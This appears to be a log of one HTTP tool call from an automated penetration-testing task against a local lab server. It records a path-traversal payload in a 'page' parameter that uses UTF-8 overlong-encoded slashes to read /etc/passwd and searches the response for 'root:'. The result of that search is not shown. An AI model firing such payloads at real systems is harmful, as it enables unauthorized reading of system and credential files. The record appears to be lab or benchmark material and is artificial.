# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: page_utf8_overlong_bypass
- **Call ID**: 3ELiw1RB79zolF8VWr3cBSQojnJ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: 'root:'
method: GET
query-params: page=..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32794/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32794/index.php)
[info] request packet (276 bytes):
GET /index.php?page=..%25c0%25af..%25c0%25af..%25c0%25af..%25c0%25af..%25c0%25af..%25c0%25afetc%25c0%25afpasswd HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32794 is open
[info] dns: 155ns, connect: 379.556µs, server: 1.454861ms, total: 2.31769ms
[info] response: HTTP/1.1 200 OK (body size: 9430)
[info] request packet [size:276] saved to /home/djx/yakit-projects/temp/http-request-4038321184.txt
[info] response packet [size:9610] saved to /home/djx/yakit-projects/temp/http-response-4076914263.txt
[info] response packet too large (9610 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: root:
``````````

## STDERR

(empty)
